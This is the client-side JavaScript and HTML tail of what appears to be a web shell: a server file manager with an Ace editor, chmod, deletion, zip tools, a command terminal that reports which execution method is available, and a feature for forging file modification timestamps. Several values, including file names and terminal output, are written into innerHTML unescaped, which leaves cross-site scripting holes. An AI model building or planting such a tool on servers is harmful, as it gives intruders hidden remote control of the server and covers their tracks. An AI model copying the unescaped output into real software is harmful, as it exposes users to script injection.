                        <div class="flex gap-3 text-xs text-gray-400 flex-wrap">
                            <span><i class="fas fa-code"></i> <span id="aceLang">${aceMode.toUpperCase()}</span></span>
                            <span><i class="fas fa-font"></i> <span id="aceFontSize">13px</span></span>
                            <span><i class="fas fa-list-ol"></i> <span id="aceLines">${lines}</span> lines</span>
                            <span><i class="fas fa-keyboard"></i> <span id="aceChars">${chars.toLocaleString()}</span> chars</span>
                        </div>
                    </div>
                    ${warningHtml}
                    <div id="ace-editor-container" class="flex-1 border border-gray-700 rounded-lg overflow-hidden" style="min-height: 450px; height: 450px;"></div>
                    <div class="mt-3 flex justify-between items-center text-xs text-gray-500 flex-wrap gap-2">
                        <div class="flex gap-3">
                            <span><i class="fas fa-info-circle"></i> <span id="cursorPosition">Ln 1, Col 1</span></span>
                            <span><i class="fas fa-lock ${readonly ? 'text-red-400' : 'text-green-400'}"></i> ${readonly ? 'Read Only Mode' : 'Editable'}</span>
                        </div>
                        <div class="flex gap-2">
                            <button onclick="toggleWrapMode()" class="hover:text-white transition px-2 py-0.5 rounded bg-gray-700 text-xs">
                                <i class="fas fa-align-left"></i> Wrap
                            </button>
                            <button onclick="toggleFontSize()" class="hover:text-white transition px-2 py-0.5 rounded bg-gray-700 text-xs">
                                <i class="fas fa-text-height"></i> Font
                            </button>
                            <button onclick="toggleTheme()" class="hover:text-white transition px-2 py-0.5 rounded bg-gray-700 text-xs">
                                <i class="fas fa-palette"></i> Theme
                            </button>
                        </div>
                    </div>
                </div>
            `;
            document.getElementById('modal').classList.remove('hidden');
            setTimeout(() => {
                initAceEditor(content, aceMode, readonly);
            }, 150);
        })
        .catch(err => {
            showToast('Cannot edit file: ' + err.message, 'error');
        });
}

function editFileRaw(path) {
    editFile(path, true);
}

function initAceEditor(content, mode, readonly) {
    const container = document.getElementById('ace-editor-container');
    if (!container) return;
    if (aceEditor) {
        try { aceEditor.destroy(); } catch(e) {}
        aceEditor = null;
    }
    try {
        aceEditor = ace.edit("ace-editor-container");
        aceEditor.setTheme("ace/theme/monokai");
        aceEditor.session.setMode(`ace/mode/${mode}`);
        aceEditor.setReadOnly(readonly);
        aceEditor.setValue(content, -1);
        aceEditor.setOptions({
            fontSize: "13px",
            showPrintMargin: false,
            wrap: true,
            enableBasicAutocompletion: true,
            enableLiveAutocompletion: true,
            enableSnippets: false,
            highlightActiveLine: true,
            highlightSelectedWord: true,
            showLineNumbers: true,
            showGutter: true,
            useWorker: false
        });
        aceEditor.selection.on("changeCursor", function() {
            const pos = aceEditor.getCursorPosition();
            const cursorSpan = document.getElementById('cursorPosition');
            if (cursorSpan) cursorSpan.innerHTML = `Ln ${pos.row + 1}, Col ${pos.column + 1}`;
        });
        aceEditor.session.on("change", function() {
            const lines = aceEditor.session.getLength();
            const chars = aceEditor.getValue().length;
            const linesSpan = document.getElementById('aceLines');
            const charsSpan = document.getElementById('aceChars');
            if (linesSpan) linesSpan.innerHTML = lines;
            if (charsSpan) charsSpan.innerHTML = chars.toLocaleString();
        });
        aceEditor.commands.addCommand({
            name: "save",
            bindKey: { win: "Ctrl-S", mac: "Command-S" },
            exec: function() { saveFileAce(); }
        });
        aceEditor.focus();
    } catch(e) {
        console.error('Ace Editor error:', e);
        showToast('Error initializing editor', 'error');
    }
}

function saveFileAce() {
    if (!aceEditor) return;
    const content = aceEditor.getValue();
    if (currentIsRaw && !confirm('⚠️ WARNING: You are about to save changes to a binary file.\n\nThis could permanently corrupt the file if not done correctly.\n\nAre you ABSOLUTELY sure you want to save?')) {
        return;
    }
    const formData = new FormData();
    formData.append('file', currentFilePath);
    formData.append('content', content);
    showToast('Saving file...', 'info');
    fetch('?action=save', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast('✅ File saved successfully', 'success');
            if (aceEditor) {
                const lines = aceEditor.session.getLength();
                const chars = aceEditor.getValue().length;
                const linesSpan = document.getElementById('aceLines');
                const charsSpan = document.getElementById('aceChars');
                if (linesSpan) linesSpan.innerHTML = lines;
                if (charsSpan) charsSpan.innerHTML = chars.toLocaleString();
            }
        }
    })
    .catch(err => {
        showToast('Save failed: ' + err.message, 'error');
    });
}

function copyToClipboardAce() {
    if (!aceEditor) return;
    const content = aceEditor.getValue();
    navigator.clipboard.writeText(content)
        .then(() => showToast('Copied to clipboard!', 'success'))
        .catch(() => showToast('Copy failed', 'error'));
}

function undoAce() {
    if (aceEditor) aceEditor.undo();
}

function redoAce() {
    if (aceEditor) aceEditor.redo();
}

function findAce() {
    if (!aceEditor) return;
    aceEditor.focus();
    aceEditor.execCommand("find");
}

function replaceAce() {
    if (!aceEditor) return;
    aceEditor.focus();
    aceEditor.execCommand("replace");
}

let aceWrapMode = true;
function toggleWrapMode() {
    if (!aceEditor) return;
    aceWrapMode = !aceWrapMode;
    aceEditor.session.setUseWrapMode(aceWrapMode);
    showToast(aceWrapMode ? 'Word Wrap: ON' : 'Word Wrap: OFF', 'info');
}

let aceFontSize = 13;
function toggleFontSize() {
    if (!aceEditor) return;
    aceFontSize = aceFontSize === 13 ? 16 : (aceFontSize === 16 ? 11 : 13);
    aceEditor.setFontSize(aceFontSize + "px");
    const fontSizeSpan = document.getElementById('aceFontSize');
    if (fontSizeSpan) fontSizeSpan.innerHTML = aceFontSize + "px";
    showToast(`Font size: ${aceFontSize}px`, 'info');
}

let aceThemeIndex = 0;
const aceThemes = ['monokai', 'github_dark', 'tomorrow_night', 'dracula', 'solarized_dark', 'chaos', 'twilight'];
function toggleTheme() {
    if (!aceEditor) return;
    aceThemeIndex = (aceThemeIndex + 1) % aceThemes.length;
    aceEditor.setTheme(`ace/theme/${aceThemes[aceThemeIndex]}`);
    showToast(`Theme: ${aceThemes[aceThemeIndex]}`, 'info');
}

let isFullscreen = false;
function toggleFullscreen() {
    const modal = document.getElementById('modal');
    const modalContent = modal.querySelector('.glass');
    const fullscreenBtn = event?.target?.closest('button');
    if (!isFullscreen) {
        modal.classList.add('modal-fullscreen');
        modalContent.classList.add('editor-fullscreen');
        if (fullscreenBtn) {
            fullscreenBtn.innerHTML = '<i class="fas fa-compress"></i> Fullscreen';
        }
        isFullscreen = true;
        setTimeout(() => {
            if (aceEditor) {
                aceEditor.resize();
                aceEditor.focus();
            }
        }, 100);
    } else {
        modal.classList.remove('modal-fullscreen');
        modalContent.classList.remove('editor-fullscreen');
        if (fullscreenBtn) {
            fullscreenBtn.innerHTML = '<i class="fas fa-expand"></i> Fullscreen';
        }
        isFullscreen = false;
        setTimeout(() => {
            if (aceEditor) {
                aceEditor.resize();
            }
        }, 100);
    }
}

document.addEventListener('keydown', function(e) {
    if (e.key === 'F11') {
        e.preventDefault();
        const modal = document.getElementById('modal');
        if (modal && !modal.classList.contains('hidden')) {
            toggleFullscreen();
        }
    }
});

function showFileInfo(path) {
    fetch(`?action=getinfo&path=${path}`)
        .then(res => res.json())
        .then(data => {
            if (data.error) {
                showToast(data.error, 'error');
                return;
            }
            const date = new Date(data.modified * 1000);
            const isDir = data.type === 'dir';
            document.getElementById('modal-title').textContent = `File Info: ${data.name}`;
            document.getElementById('modal-body').innerHTML = `
                <div class="space-y-4">
                    <div class="grid grid-cols-2 gap-4">
                        <div><label class="block text-sm text-gray-400 mb-1">Name</label><input type="text" value="${data.name}" class="w-full px-3 py-2 bg-gray-800 rounded" readonly></div>
                        <div><label class="block text-sm text-gray-400 mb-1">Type</label><input type="text" value="${isDir ? 'Directory' : 'File'}" class="w-full px-3 py-2 bg-gray-800 rounded" readonly></div>
                        <div><label class="block text-sm text-gray-400 mb-1">Size</label><input type="text" value="${data.size_fmt} (${data.size} bytes)" class="w-full px-3 py-2 bg-gray-800 rounded" readonly></div>
                        <div><label class="block text-sm text-gray-400 mb-1">Permissions</label><input type="text" value="${data.permissions}" class="w-full px-3 py-2 bg-gray-800 rounded permission-bits" readonly></div>
                        <div><label class="block text-sm text-gray-400 mb-1">Modified</label><input type="text" value="${date.toLocaleString()}" class="w-full px-3 py-2 bg-gray-800 rounded" readonly></div>
                        <div><label class="block text-sm text-gray-400 mb-1">Owner/Group</label><input type="text" value="${data.owner || 'N/A'}/${data.group || 'N/A'}" class="w-full px-3 py-2 bg-gray-800 rounded" readonly></div>
                    </div>
                    <div class="border-t border-gray-800 pt-4">
                        <div class="flex gap-2">
                            <button onclick="changePermissionsPrompt('${encodeURIComponent(data.path)}', '${data.permissions}')" class="btn btn-warning">
                                <i class="fas fa-key mr-2"></i> Change Permissions
                            </button>
                            <button onclick="changeTimestampPrompt('${encodeURIComponent(data.path)}', '${date.toISOString().split('T')[0]}')" class="btn btn-warning">
                                <i class="fas fa-calendar-alt mr-2"></i> Change Timestamp
                            </button>
                            <button onclick="closeModal()" class="btn btn-secondary ml-auto">Close</button>
                        </div>
                    </div>
                </div>
            `;
            document.getElementById('modal').classList.remove('hidden');
        });
}

function changePermissionsPrompt(path, currentPerms) {
    let newPerms;
    if (isWindows) {
        newPerms = prompt('Enter permissions (444 = read-only, 666 = writable):', currentPerms);
    } else {
        newPerms = prompt('Enter new permissions (e.g., 0755, 0644):', currentPerms);
    }
    if (!newPerms || newPerms === currentPerms) return;
    if (!isWindows && !/^[0-7]{3,4}$/.test(newPerms)) {
        showToast('Invalid permissions format. Use 3-4 octal digits (e.g., 0755)', 'error');
        return;
    }
    const formData = new FormData();
    formData.append('path', decodeURIComponent(path));
    formData.append('mode', newPerms);
    fetch('?action=chmod', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast(`Permissions changed to ${newPerms}`, 'success');
            loadDir(currentDir);
        }
    });
}

function changeTimestampPrompt(path, currentDate) {
    const newDate = prompt('Enter new date/time (YYYY-MM-DD HH:MM:SS):', `${currentDate} 12:00:00`);
    if (!newDate) return;
    const formData = new FormData();
    formData.append('path', decodeURIComponent(path));
    formData.append('date', newDate);
    fetch('?action=touchdate', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast(`Timestamp changed to ${newDate}`, 'success');
            loadDir(currentDir);
        }
    });
}

function downloadFile(path) {
    window.open(`?action=download&file=${path}`, '_blank');
}

function deleteItem(path) {
    if (!confirm('Are you sure you want to delete this item?')) return;
    const formData = new FormData();
    formData.append('path', decodeURIComponent(path));
    fetch('?action=delete', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast('Item deleted', 'success');
            selectedFiles.delete(decodeURIComponent(path));
            updateSelectedCount();
            loadDir(currentDir);
        }
    })
    .catch(err => {
        showToast('Delete failed', 'error');
    });
}

function renameItem(path) {
    const oldName = decodeURIComponent(path).split(/[\/\\]/).pop();
    const newName = prompt('Enter new name:', oldName);
    if (!newName || newName === oldName) return;
    const formData = new FormData();
    formData.append('old', decodeURIComponent(path));
    formData.append('new', newName);
    fetch('?action=rename', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast('Renamed successfully', 'success');
            loadDir(currentDir);
        }
    })
    .catch(err => {
        showToast('Rename failed', 'error');
    });
}

function createFolder() {
    const name = document.getElementById('folder-name').value.trim();
    if (!name) {
        showToast('Enter folder name', 'error');
        return;
    }
    const formData = new FormData();
    formData.append('dir', currentDir);
    formData.append('name', name);
    fetch('?action=mkdir', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast('Folder created', 'success');
            document.getElementById('folder-name').value = '';
            loadDir(currentDir);
        }
    })
    .catch(err => {
        showToast('Create failed', 'error');
    });
}

function createFile() {
    const name = document.getElementById('file-name').value.trim();
    if (!name) {
        showToast('Enter file name', 'error');
        return;
    }
    const formData = new FormData();
    formData.append('dir', currentDir);
    formData.append('name', name);
    fetch('?action=touch', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast('File created', 'success');
            document.getElementById('file-name').value = '';
            loadDir(currentDir);
        }
    })
    .catch(err => {
        showToast('Create failed', 'error');
    });
}

function extractArchive(path) {
    const target = prompt('Extract to directory:', currentDir) || currentDir;
    const formData = new FormData();
    formData.append('file', decodeURIComponent(path));
    formData.append('dir', target);
    fetch('?action=unzip', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast('Archive extracted', 'success');
            loadDir(currentDir);
        }
    })
    .catch(err => {
        showToast('Extract failed', 'error');
    });
}

function toggleSelect(path, checked) {
    const decodedPath = decodeURIComponent(path);
    if (checked) {
        selectedFiles.add(decodedPath);
    } else {
        selectedFiles.delete(decodedPath);
    }
    updateSelectedCount();
}

function toggleSelectAll(checked) {
    document.querySelectorAll('.file-check').forEach(cb => {
        cb.checked = checked;
        const row = cb.closest('tr');
        if (row) {
            const path = row.dataset.path;
            if (path) {
                const decodedPath = decodeURIComponent(path);
                if (checked) {
                    selectedFiles.add(decodedPath);
                } else {
                    selectedFiles.delete(decodedPath);
                }
            }
        }
    });
    updateSelectedCount();
}

function selectAll() {
    toggleSelectAll(true);
}

function clearSelection() {
    toggleSelectAll(false);
}

function updateSelectedCount() {
    document.getElementById('selected-count').textContent = `${selectedFiles.size} selected`;
    document.getElementById('select-all').checked = selectedFiles.size > 0 &&
        selectedFiles.size === document.querySelectorAll('.file-check').length;
}

function deleteSelected() {
    if (selectedFiles.size === 0) {
        showToast('No files selected', 'warning');
        return;
    }
    if (!confirm(`Delete ${selectedFiles.size} selected items? This action cannot be undone.`)) return;
    const paths = Array.from(selectedFiles);
    const formData = new FormData();
    formData.append('paths', JSON.stringify(paths));
    fetch('?action=deletemultiple', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.success) {
            const results = data.results || {};
            let message = `✅ ${results.success || 0} item(s) deleted`;
            if (results.failed && results.failed > 0) {
                message += `, ❌ ${results.failed} failed`;
                if (results.errors && results.errors.length > 0) {
                    showToast(message + '<br>' + results.errors.slice(0, 3).join('<br>'), 'warning', true);
                } else {
                    showToast(message, 'warning');
                }
            } else {
                showToast(message, 'success');
            }
            selectedFiles.clear();
            updateSelectedCount();
            loadDir(currentDir);
        } else {
            showToast(data.error || 'Delete failed', 'error');
        }
    })
    .catch(err => {
        showToast('Delete failed: ' + err.message, 'error');
    });
}

function zipSelected() {
    if (selectedFiles.size === 0) {
        showToast('No files selected', 'warning');
        return;
    }
    const name = prompt('Archive name:', 'archive.zip') || 'archive.zip';
    const formData = new FormData();
    formData.append('dir', currentDir);
    formData.append('name', name);
    formData.append('targets', JSON.stringify(Array.from(selectedFiles)));
    fetch('?action=zip', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            showToast(`Archive created: ${data.archive}`, 'success');
            selectedFiles.clear();
            updateSelectedCount();
            loadDir(currentDir);
        }
    })
    .catch(err => {
        showToast('Archive failed', 'error');
    });
}

function closeModal() {
    document.getElementById('modal').classList.add('hidden');
}

function logout() {
    if (confirm('Are you sure you want to logout?')) {
        window.location.href = '?logout=1';
    }
}

function escapeHtml(str) {
    if (!str) return '';
    return str.replace(/[&<>]/g, function(m) {
        if (m === '&') return '&amp;';
        if (m === '<') return '&lt;';
        if (m === '>') return '&gt;';
        return m;
    });
}

document.addEventListener('click', function(e) {
    const crumb = e.target.closest('#breadcrumbs a');
    if (crumb) {
        e.preventDefault();
        loadDir(crumb.dataset.fmDir);
    }
});

document.addEventListener('keydown', function(e) {
    if ((e.ctrlKey || e.metaKey) && e.key === 'r') {
        e.preventDefault();
        loadDir(currentDir);
    }
    if ((e.ctrlKey || e.metaKey) && e.key === 't') {
        e.preventDefault();
        document.getElementById('command-input').focus();
    }
    if (e.key === 'Escape' && !document.getElementById('modal').classList.contains('hidden')) {
        closeModal();
    }
    if (e.key === 'Escape' && !document.getElementById('dir-picker-modal').classList.contains('hidden')) {
        closeDirPickerModal();
    }
});

window.onload = function() {
    loadDir(currentDir);
    updateTerminalPrompt();
    setupDragDrop();
    setTimeout(() => {
        fetch('?action=execute', {
            method: 'POST',
            body: new FormData()
        })
        .then(res => res.json())
        .then(data => {
            const output = document.getElementById('terminal-output');
            const methodEl = document.getElementById('exec-method');
            if (data.success) {
                output.innerHTML = `<div class="output">${data.output || 'Terminal ready'}</div>`;
                methodEl.textContent = data.method || 'Unknown';
                methodEl.className = 'text-xs px-2 py-1 bg-green-900/30 text-green-400 rounded';
            } else {
                output.innerHTML = `<div class="error">${data.error || 'Terminal not available'}</div>`;
                methodEl.textContent = 'Disabled';
                methodEl.className = 'text-xs px-2 py-1 bg-red-900/30 text-red-400 rounded';
            }
            output.scrollTop = output.scrollHeight;
        });
    }, 1000);
};
    </script>
</body>
</html>